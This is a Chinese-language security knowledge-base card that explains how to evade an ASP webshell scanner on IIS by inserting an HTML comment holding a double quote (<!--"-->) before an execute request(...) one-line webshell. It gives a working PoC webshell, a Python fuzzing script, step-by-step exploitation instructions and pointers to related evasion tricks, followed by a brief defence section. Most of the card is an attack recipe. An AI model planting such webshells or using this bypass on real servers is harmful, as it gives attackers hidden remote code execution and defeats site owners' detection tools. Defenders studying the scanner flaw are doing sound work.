---
id: web-dotnet-iis-asp-webshell-html-comment-quote-fuzz-bypass
title: ASP 一句话木马插入 <!--"-->（HTML 注释夹双引号）绕过某 Webshell 查杀器：对 <% 与 execute 之间逐字节 fuzzing 找到的解析缺陷
type: scenario
domain: web
path: web/dotnet/iis
technique: asp-webshell-html-comment-quote-fuzz-scanner-bypass
tags:
- web
- asp
- iis
- webshell
- av-evasion
- obfuscation
- defense-evasion
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1459
  verified_at: '2026-12-21T06:25:24+08:00'
  notes: 已对照原文与图03/04/05/09/10/11核对：<!--"--> 插入位置与 PoC、256 样本 fuzz 仅 122 检出（图09）、另一款 IIS 查杀器只报 0.asp 不报 1.asp（图11）均与原文一致；修正一处：原文 256 样本中 134 个未检出，并非双引号为唯一未检出单字符，已改为『从 fuzz_34.asp 发现双引号』；查杀产品名/作者名未入卡；domain=web 与 path 首段一致；与既有 execute-obfuscation 卡机制不同，--force 理由成立。
url: /docs/web/dotnet/iis/web-dotnet-iis-asp-webshell-html-comment-quote-fuzz-bypass/
draft: false
kb_aliases:
- ASP 一句话 HTML 注释双引号绕过
- <!--"--> 绕过查杀
- ASP 逐字节 fuzz 查杀绕过
- fuzz_34 双引号绕过
- ASP 注释符绕过
- VBScript HTML 注释绕过
---

## 一句话结论

某类 ASP Webshell 静态查杀器在解析 `<% %>` 脚本块时存在缺陷：在第一个 `<%` 之后、`execute` 之前插入 `<!--"-->`（VBScript 可用的 HTML 注释 `<!-- -->` 中间夹一个双引号），原本会被拦的 `execute request(...)` 一句话木马既能正常执行、查杀器又报不出异常。这个字符来自对 `<%` 与 `execute` 之间逐字节插入 0-255 的 fuzzing：256 个样本只检出 122 个；原文从其中一个未检出样本 `fuzz_34.asp` 发现它只比基线多了一个双引号 `"`（chr(34)），再把双引号包进 HTML 注释就得到既能执行又能绕过检测的 `<!--"-->`。

## 原理

- 经典 ASP 由 IIS 的 asp.dll 解释，代码块 `<% %>` 默认按 VBScript 执行。原文列出 ASP 中 VBScript 可用的 5 种注释：`'` 单引号、`REM`、`//`（仅 IIS）、`<!-- -->`（仅 IIS）、`/* */`（仅 JScript）。
- 原文 fuzz：以 `<% {0} execute(request("密码")) %>` 为模板，在 `<%` 与 `execute` 之间逐字节插入 chr(0)…chr(255) 生成 256 个测试文件（Python 脚本），查杀器扫描结果“检出文件数 256 / 可疑文件 122” —— 只有 122 个被检出。
- 未被检出的样本之一 `fuzz_34.asp` 只比基线多一个双引号 `"`；但单独插入双引号会破坏 VBScript 语法（原文：插入多个 `"` 后脚本不能正常执行）。
- 结合 HTML 注释：`<!--"-->` 整行对 VBScript 是一个单行注释，注释里的双引号不影响解析；查杀器在 `<!--` 与 `"` 的组合上出现解析缺陷而完全不报。
- 原文测试另一款 IIS 查杀器也部分存在同一缺陷：只要在对应位置插入 `<!--"-->` 字符串，原本被报“网页木马”的脚本就不再检出。
- 边界：对另一种分模式查杀的 IIS 查杀器无效（原文未绕过）；效果取决于查杀器实现与规则版本，原文测试版本为 2018 年前后。

## 触发条件

- IIS 经典 ASP 站点，攻击者能把 .asp 写入可执行目录。
- 目标 Webshell 查杀器对 `<!-- -->` 与双引号组合的解析存在缺陷（规则未覆盖）。
- 攻击者能以请求参数向脚本提供要执行的 VBScript。

## 利用步骤

1. 基线：`<% execute request("密码") %>` 会被查杀器检出。
2. 在第一个 `<%` 之后、`execute` 之前插入一行 `<!--"-->`。
3. 将脚本放入 ASP 可执行目录。
4. 用 ASP 一句话客户端带参数请求（参数值即 VBScript 代码），确认能正常执行；再用查杀器扫描确认不再告警。
5. 更简单的方法：直接对任意 ASP 木马在 `<%` 后的正确位置插入 `<!--"-->`，原文称“其它几乎所有的 ASP 木马脚本”都可借此绕过。

## PoC

```asp
<%
<!--"-->
execute request("pwd")
%>
```

（原文密码字段为作者 ID，此处以 `pwd` 代替。原文 fuzz 生成脚本（节选）：）

```python
#!/usr/bin/env python
# coding:utf-8
import os

def generate(count):
    template = """
<%
{0}
execute(request("pwd"))
%>""".format(chr(count))
    with open(os.path.join(path, "fuzz_{}.asp".format(count)), 'w') as f:
        f.write(template)

path = r"/path/to/yours/"

for c in range(0, 256):
    generate(c)
```

## 变体与关联

- 同款查杀器的另一条解析缺陷绕过（`'%>` 截断 + 海量 `<%%>` 垃圾 + 指定位置 `<??>`）：[[web-dotnet-iis-asp-webshell-quote-tag-truncation-garbage-fill-bypass]]。
- VBScript 类事件内 eval 绕过另一种查杀器的极限模式：[[web-dotnet-iis-asp-webshell-class-event-eval-bypass]]。
- Chr 偏移编码 + 解码函数 + Execute（绕过通用模式、覆盖 8 款工具）：[[web-dotnet-iis-asp-webshell-chr-offset-percent-decode-execute-bypass]]。
- ScriptControl COM 执行 VBScript：[[web-dotnet-iis-asp-scriptcontrol-createobject-addobject-webshell]]。
- 已有的通用 ASP 免杀手法（变量中转 + 多块拆分 + 注释包裹）：[[web-dotnet-iis-asp-webshell-execute-obfuscation]]。
- 原文背景中只部分有效、未单独成卡的手段：UTF-7 脚本编码（`<%@codepage=65000%>` 配合 `response.codepage=65001`）与 VBScript.Encode（`<%@ LANGUAGE = "VBScript.Encode"%>`，screnc.exe 编码）能绕过较多工具，但会被某查杀器识别为“UTF-7 编码脚本”或先解码再查杀。

## 检测与防御

- 查杀器先做语法归一化（拼接所有脚本块、大小写折叠、正确去注释）再做特征匹配，修复对 HTML 注释 + 引号的解析缺陷。
- 改用 VBScript 语法级/数据流分析（Request → Eval/Execute/ExecuteGlobal），而不是正则黑名单。
- Web 目录禁止写入脚本、不需要 ASP 时移除 asp.dll 映射、文件完整性监控；开启脚本块日志/请求体检测。
